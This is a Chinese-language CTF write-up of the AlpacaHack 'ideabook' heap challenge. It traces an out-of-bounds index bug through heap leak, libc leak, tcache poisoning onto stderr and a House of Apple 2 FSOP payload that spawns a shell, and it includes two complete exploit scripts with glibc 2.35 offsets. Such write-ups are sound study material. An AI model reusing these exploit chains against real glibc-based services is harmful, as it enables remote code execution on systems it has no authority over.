# ideabook Writeup

## 题目信息
- 比赛：AlpacaHack Round 6 (Pwn) 2024
- 类别：pwn, linux
- 分值：None (10 solves)
- 作者：ptr-yudai
- 协议：tcp / 端口 9999
- libc：Ubuntu GLIBC 2.35-0ubuntu3.8 (Ubuntu 22.04)

## 题目概述

一个经典的 note 管理堆题，提供 create / edit / read / delete 四种操作。
note 的指针和大小分别存放在两个全局数组 `note_list` 和 `size_list` 中
（均为 `MAX_NOTE = 8` 个元素的数组）。

由于索引边界检查写错（用了 `sizeof` 字节数而非元素个数，且用了 `>` 而非
`>=`），导致可以用越界索引 8..16 访问这两个全局数组之外的内存。其中索引 16
的 `size_list[16]` 恰好和 `note_list[0]` 的低 2 字节重叠，这使得我们可以把
某个 note 的 size 破坏成一个很大的值，从而获得 **堆溢出** 和 **堆越界读**，
最终完成 libc leak + tcache poisoning + FSOP getshell。

### 二进制保护
- **PIE** enabled (ET_DYN)
- **Full RELRO** (GOT 不可写)
- **NX** enabled
- 无 canary（堆题，栈上无数组）

Full RELRO 意味着不能打 GOT overwrite，需要走 IO_FILE (FSOP) 路线。

## 源码分析

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#define MAX_NOTE 8

unsigned short size_list[MAX_NOTE];   // 8 * 2 = 16 bytes
unsigned char *note_list[MAX_NOTE];   // 8 * 8 = 64 bytes

size_t get_val(const char *s) { /* scanf("%ld%*c", &val) ... */ }

size_t get_index() {
  size_t idx;
  idx = get_val("Index: ");
  if (idx > sizeof(size_list)) {   // <-- BUG!
    puts("[-] Invalid index");
    exit(1);
  }
  return idx;
}

size_t get_size() {
  size_t sz;
  sz = get_val("Size: ");
  if (sz > 0x100) { puts("[-] Invalid size"); exit(1); }
  return sz;
}

int main() {
  setbuf(stdin, NULL);
  setbuf(stdout, NULL);           // 注意: stderr 没有被 setbuf
  puts("1. Create\n2. Edit\n3. Read\n4. Delete");
  while (1) {
    switch (get_val("> ")) {
      case 1: // Create  -> malloc + 存指针 + memset
      case 2: // Edit    -> fgets(note_list[idx], size_list[idx], stdin)
      case 3: // Read    -> fwrite(note_list[idx], size_list[idx], 1, stdout)
      case 4: // Delete  -> free + 置 NULL (没有 UAF, 没有双free)
      default: return 0;           // 退出触发 stdio flush
    }
  }
}
```

delete 有正确置空，所以本身没有 UAF/Double Free。漏洞完全来自越界索引。

## 漏洞：越界索引 (OOB Index)

### 错误的边界检查

```c
if (idx > sizeof(size_list))   // sizeof(size_list) == 16 (字节数!)
```

- `sizeof(size_list)` 返回的是数组的 **字节数 16**，而不是元素个数 8。
- 而且比较用的是 `>` 而不是 `>=`。
- 所以合法索引范围被判定为 `0..16`，而数组实际只有 `0..7`，
  索引 `8..16` 全都是 **越界访问**。

### BSS 内存布局（关键）

从二进制符号表确认的全局变量地址（BSS 段 0x4020 起）：

```
0x4020  stdout  (FILE*, 8 bytes)
0x4030  stdin   (FILE*, 8 bytes)
0x4038  completed.0
0x4040  size_list[0..7]   (unsigned short x8 = 16 bytes)  0x4040~0x404F
0x4050  (对齐填充, 16 bytes)
0x4060  note_list[0..7]   (unsigned char* x8 = 64 bytes) 0x4060~0x409F
0x40A0  _end
```

计算越界索引 16 落在哪里：

| 数组访问 | 地址 | 含义 |
|---|---|---|
| `size_list[16]` | `0x4040 + 16*2 = 0x4060` | **正好覆盖 `note_list[0]` 的低 2 字节** |
| `note_list[16]` | `0x4060 + 16*8 = 0x40E0` | BSS 之后同一页内（可写） |

**核心重叠**：`size_list[16]` 的地址 == `note_list[0]` 的地址。

### 利用重叠制造堆溢出

1. `create(16, 0)`：在 `note_list[16]`（0x40E0）存入一个 malloc(0) 的小 chunk
   指针，并把 `size_list[16]`（0x4060，即 `note_list[0]` 低 2 字节）写为 0。
2. `create(0, 0x18)`：在 `note_list[0]`（0x4060）写入新 chunk 的堆指针。
   这同时把 `size_list[16]`（同一地址的低 2 字节）**污染成堆指针的低 16 位**，
   这是一个很大的值（通常几千~几万）。
3. 此后对索引 16 做 `edit(16, data)` / `read(16)` 时，使用的 size 就是这个
   被污染的大值，从而对 `note_list[16]` 指向的小 chunk 产生 **堆溢出写 / 越界读**。

> 原作者注：也可以选择破坏指针方向来打，但堆溢出方向更简单，故采用溢出路线。

## 攻击流程

总思路（来自作者 ptr-yudai 的官方 writeup）：

> 堆溢出 → leak heap (bypass safe-linking) → 伪造大 chunk 进 unsorted bin leak
> libc → tcache poisoning 把 chunk 分配到 `_IO_2_1_stderr_` →
> 覆写 stderr FILE 结构 → 程序退出时 FSOP 触发 `system(";sh")` → getshell

环境：远程 `nc target 9999`，附件含 `libc.so.6` (glibc 2.35)。

### 关键 libc 偏移 (glibc 2.35, Ubuntu 22.04)

| 符号 | 偏移 |
|---|---|
| `system` | `libcbase + 0x50d70` |
| `_IO_2_1_stderr_` | `libcbase + 0x21b6a0` |
| `_IO_wfile_jumps` | `libcbase + 0x2170c0` |
| `main_arena` | `libcbase + 0x21ac80` |
| unsorted bin 泄露目标 | `libcbase + 0x21ace0` (= `main_arena + 0x60`) |
| 伪造 vtable 目标 | `libcbase + 0x217080` (= `_IO_wfile_jumps - 0x40`) |

### Step 1 — 制造堆溢出 + Leak Heap

```python
create(16, 0x00)   # OOB note, size_list[16] = 0 (覆盖 note_list[0] 低2字节)
create(0, 0x18)    # note_list[0] 写入堆指针 -> size_list[16] 被污染成大值
create(1, 0x18)
delete(1)          # chunk 1 进 tcache, fd 被 safe-linking 修饰
create(2, 0x100)
create(3, 0x100)
create(4, 0x100)
create(5, 0x100)
edit(5, p64(0x21) * (0x100//8 - 1))   # 在 chunk5 里铺满假的 0x21 chunk header,
                                      # 防止后续 free 时 size 检查出错
leak = read(16)    # 用被污染的大 size 越界读, 读出堆上数据
heap_base = u64(leak[0x40:0x48]) << 12  # tcache fd 被 XOR(addr>>12),
                                       # 单链表尾为 0, 所以值 = addr>>12,
                                       # <<12 还原出堆基址(低12位为0)
```

### Step 2 — Leak Libc

利用 `edit(16)` 的堆溢出，覆盖 chunk 1 的 size 为一个很大的值（如 0x421），
然后 `delete(1)` 让它进入 **unsorted bin**。unsorted bin 的 fd/bk 指向
`main_arena + 0x60`（即 `libcbase + 0x21ace0`），再 `read(16)` 越界读出来。

```python
create(1, 0x18)                            # 重新分配 chunk 1
edit(16, b"A"*0x18
      + p64(0x21)                           # 保持 chunk0 的 header
      + b"B"*0x18
      + p64(0x421))                         # 篡改 chunk1 的 size 为大块
delete(1)                                   # chunk1 -> unsorted bin
leak = read(16)
libc_base = u64(leak[0x40:0x48]) - 0x21ace0  # main_arena + 0x60 的偏移
```

### Step 3 — Tcache Poisoning 瞄准 stderr

分配两个 0xe0 的 chunk（落入 0xf0 tcache bin），依次 free（7->6），

然后用 `edit(16)` 堆溢出篡改 tcache 链表 fd，指向 `_IO_2_1_stderr_`
（safe-linking 需要 XOR `heap_base >> 12`）：

```python
create(6, 0xe0)
create(7, 0xe0)
delete(7)
delete(6)
target = libc_base + 0x21b6a0            # _IO_2_1_stderr_
edit(16, b"A"*0x18
      + p64(0x21)
      + b"B"*0x18
      + p64(0xf1)                        # 假 chunk size (0xe0 对应的 bin)
      + p64(target ^ (heap_base >> 12))) # safe-linking 修饰后的 fd
```

接下来连续 `create` 两次 0xe0：第一次消费掉原来的 chunk，第二次就会
**返回 `_IO_2_1_stderr_` 这块内存**，从而可以 `edit` 覆写整个 stderr
FILE 结构。

### Step 4 — FSOP 覆写 stderr 触发 system(";sh")

这是经典的 **House of Apple 2** / IO_FILE FSOP 技巧。利用 glibc 2.35
中 wide-character IO 路径的虚表派发，最终调用 `system(fp)`。

当程序 `return 0`（发送菜单 `5`）时，`exit()` → `_IO_cleanup` →
`_IO_flush_all_lockp` 会遍历 `_IO_list_all` 链表 flush 所有 FILE。
被篡改的 stderr 会被 `_IO_OVERFLOW` 处理。

由于 `_mode != 0`，走 wide 路径：
`_IO_wfile_overflow` → `_IO_wdoallocbuf` →
`fp->_wide_data->_wide_vtable->__doallocate(fp)`。

通过精心布局让这个虚函数调用落到 `system(fp)`：

```python
create(6, 0xe0)   # 消费掉 tcache 第一个
create(7, 0xe0)   # 返回 _IO_2_1_stderr_ !

stderr = libc_base + 0x21b6a0
system = libc_base + 0x50d70
wfile_jumps = libc_base + 0x2170c0

payload  = p32(0xfbad0101) + b";sh\0"          # _flags: 正常标志 + ";sh" 命令串
                                              # system(fp) 时 fp 开头即此字节,
                                              # sh -c '\x..\x..;sh' -> 执行 sh
payload += b"\x00" * (0x58 - len(payload))
payload += p64(system)                          # 偏移0x58: 被当作 __doallocate 调用
payload += b"\x00" * (0x88 - len(payload))
payload += p64(stderr - 0x10)                   # _lock (避免崩溃)
payload += b"\x00" * (0xa0 - len(payload))
payload += p64(stderr - 0x10)                   # _wide_data -> stderr-0x10 (自指)
payload += b"\x00" * (0xc0 - len(payload))
payload += p32(1)                               # _mode != 0 -> 走 wide 路径
payload += b"\x00" * (0xd0 - len(payload))
payload += p64(stderr - 0x10)                   # _wide_data->_wide_vtable (自指)
payload += p64(wfile_jumps - 0x40)              # FILE vtable = _IO_wfile_jumps - 0x40
                                              # 使 __doallocate 派发落到 system
edit(7, payload[:-1])   # fgets 不写末尾换行, 故去掉最后一字节

# 触发: 发送非 1-4 的菜单项 -> default -> return 0 -> exit -> flush stderr
sendlineafter("> ", "5")
sendline("cat /flag*")   # 拿到 flag
```

### Step 5 — 读取 flag

获得 shell 后，`cat /flag*`（题目把 flag 重命名为 `/flag-<md5>.txt`，
用通配符即可命中）。

flag 格式为 `Alpaca{***REDACTED***}`，提交到 flag_checker 即可。

## 完整 Exploit (ptrlib)

> 作者 ptr-yudai 的官方预期解，使用 ptrlib：

```python
from ptrlib import *
import os

HOST = os.getenv("HOST", "localhost")
PORT = int(os.getenv("PORT", "9999"))

def create(index, size):
    sock.sendlineafter("> ", "1")
    sock.sendlineafter(": ", index)
    sock.sendlineafter(": ", size)
def edit(index, data):
    sock.sendlineafter("> ", "2")
    sock.sendlineafter(": ", index)
    sock.sendlineafter(": ", data)
def read(index):
    sock.sendlineafter("> ", "3")
    sock.sendlineafter(": ", index)
    sock.recvuntil("Content: ")
    return sock.recvuntil("> ", drop=True, lookahead=True)
def delete(index):
    sock.sendlineafter("> ", "4")
    sock.sendlineafter(": ", index)

libc = ELF("../distfiles/libc.so.6")
sock = Socket(HOST, PORT)

# --- Step 1: 制造堆溢出 + leak heap ---
create(16, 0x00)
create(0, 0x18)
create(1, 0x18)
delete(1)
create(2, 0x100)
create(3, 0x100)
create(4, 0x100)
create(5, 0x100)
edit(5, p64(0x21) * (0x100//8 - 1))   # 铺假 chunk header

leak = read(16)
heap_base = u64(leak[0x40:0x48]) << 12
logger.info("heap = " + hex(heap_base))

# --- Step 2: leak libc ---
create(1, 0x18)
edit(16, b"A"*0x18 + p64(0x21) + b"B"*0x18 + p64(0x421))  # 篡改 chunk1 size
delete(1)
leak = read(16)
libc.base = u64(leak[0x40:0x48]) - libc.main_arena() - 0x60

# --- Step 3: tcache poisoning -> stderr ---
create(6, 0xe0)
create(7, 0xe0)
delete(7)
delete(6)
target = libc.symbol("_IO_2_1_stderr_")
edit(16, b"A"*0x18 + p64(0x21) + b"B"*0x18 + p64(0xf1)
          + p64(target ^ (heap_base >> 12)))

# --- Step 4: 覆写 stderr (FSOP / House of Apple 2) ---
create(6, 0xe0)
create(7, 0xe0)   # 返回 stderr
payload  = p32(0xfbad0101) + b";sh\0"
payload += b"\x00" * (0x58 - len(payload))
payload += p64(libc.symbol("system"))
payload += b"\x00" * (0x88 - len(payload))
payload += p64(libc.symbol("_IO_2_1_stderr_") - 0x10)
payload += b"\x00" * (0xa0 - len(payload))
payload += p64(libc.symbol("_IO_2_1_stderr_") - 0x10)
payload += b"\x00" * (0xc0 - len(payload))
payload += p32(1)
payload += b"\x00" * (0xd0 - len(payload))
payload += p64(libc.symbol("_IO_2_1_stderr_") - 0x10)
payload += p64(libc.symbol("_IO_wfile_jumps") + 0x18 - 0x58)
edit(7, payload[:-1])

# --- Step 5: 触发 ---
sock.sendlineafter("> ", "5")   # default -> return 0 -> exit -> flush stderr -> sh
sock.sendline("cat /flag*")

sock.sh()
```

## 完整 Exploit (pwntools 版, 含硬编码偏移)

> 来自 naup96321 的 writeup，使用 pwntools + 手算偏移，便于在没有 ptrlib
> 的环境里复现。偏移针对 glibc 2.35 (Ubuntu 22.04)。

```python
from pwn import *

r = remote("target", 9999)

def create(idx, size):
    sla(b"> ", b'1'); sla(b"Index: ", str(idx).encode()); sla(b"Size: ", str(size).encode())
def edit(idx, ctx):
    sla(b"> ", b"2"); sla(b"Index: ", str(idx).encode()); sla(b"Content: ", ctx)
def read(idx):
    sla(b"> ", b"3"); sla(b"Index: ", str(idx).encode())
def delete(idx):
    sla(b"> ", b"4"); sla(b'Index: ', str(idx).encode())

### Step 1: 堆溢出 + leak heap
create(16, 0)
create(0, 32)
create(1, 0x30)
create(2, 0x30)
delete(1)
delete(2)
create(3, 0x100)
create(4, 0x100)
create(5, 0x100)
create(6, 0x100)
edit(6, p64(0x31)*0x10)          # 假 chunk header

read(16)
leakdata = r.recv(0x60)
leakheap = u64(leakdata[0x58:0x60].ljust(8,b'\x00')) << 4   # 还原堆基址
heapbase = leakheap

### Step 2: leak libc
edit(16, b'a'*0x18 + p64(0x421))  # 篡改 chunk size -> unsorted bin
delete(0)
create(0, 32)
read(16)
leakdata = r.recv(0x100)
leaklibc = u64(leakdata[0x58:0x60]) >> 8
libcbase = leaklibc - 0x21ace0

### Step 3: tcache poisoning -> stderr
create(7, 0xe0)
create(8, 0xe0)
delete(8)
delete(7)
fake_chunk = libcbase + 0x21b6a0                     # _IO_2_1_stderr_
fake_addr  = fake_chunk ^ ((heapbase + 0x2f0) >> 12) # safe-linking
edit(16, b'b'*0x10 + p64(0) + p64(0x31) + b'b'*0x20
          + p64(0) + p64(0xe1) + p64(fake_addr) + p64(0))

### Step 4: 覆写 stderr
create(9, 0xe0)
create(10, 0xe0)
libc_system     = libcbase + 0x50d70
libc_IO21stderr = libcbase + 0x21b6a0
payload  = p32(0xfbad0101) + b";sh\x00"
payload += b'\x00' * (0x58 - len(payload))
payload += p64(libc_system)
payload += b'\x00' * (0x88 - len(payload))
payload += p64(libc_IO21stderr - 0x10)
payload += b'\x00' * (0xa0 - len(payload))
payload += p64(libc_IO21stderr - 0x10)
payload += b'\x00' * (0xc0 - len(payload))
payload += p32(1)
payload += b'\x00' * (0xd0 - len(payload))
payload += p64(libc_IO21stderr - 0x10)
payload += p64(libcbase + 0x217080)   # _IO_wfile_jumps - 0x40
edit(10, payload[:-1])

### Step 5: 触发
sla(b'> ', b'5')
r.sendline("cat /flag*")
r.interactive()
```

## 技术要点总结

1. **越界索引**：`idx > sizeof(size_list)` 用了字节数(16)而非元素数(8)，
   且 `>` 应为 `>=`，允许索引 0..16，索引 8..16 越界。
2. **size_list[16] 与 note_list[0] 重叠**：在 0x4060 处，`unsigned short`
   的 `size_list[16]` 正好落在 `note_list[0]` 指针的低 2 字节上，写入
   堆指针后 size 被污染成大值 → 堆溢出 + 越界读。
3. **safe-linking bypass**：glibc 2.32+ 的 tcache/fastbin fd 被
   `XOR(addr >> 12)` 修饰，需要先 leak heap 才能伪造 fd。
4. **unsorted bin leak libc**：溢出篡改 chunk size 后 free 进 unsorted bin，
   fd/bk 指向 `main_arena + 0x60`，读出算出 libc 基址。
5. **tcache poisoning**：把 tcache 链表 fd 指向 `_IO_2_1_stderr_`，
   下次 malloc 返回该地址，可直接覆写 stderr 的 FILE 结构。
6. **FSOP / House of Apple 2**：Full RELRO 下不能打 GOT，改打 IO_FILE。
   伪造 stderr 的 `_wide_data` 自指 + vtable 偏移，使退出 flush 时
   `_IO_wfile_overflow → _IO_wdoallocbuf → __doallocate` 派发到
   `system(fp)`，而 `fp->_flags` 开头就是 `;sh`，从而 `sh -c ';sh'`
   启动 shell。

## 注意事项

- stderr 在源码中 **没有被 `setbuf`**，但退出时 `_IO_cleanup` 仍会 flush
  所有 FILE，这是 FSOP 的触发点。
- 题目把 `/flag.txt` 重命名为 `/flag-<md5>.txt`，用 `cat /flag*` 通配即可。
- flag 形如 `Alpaca{***REDACTED***}`，本题实际 flag 已 REDACTED：
  `Alpaca{***REDACTED***}`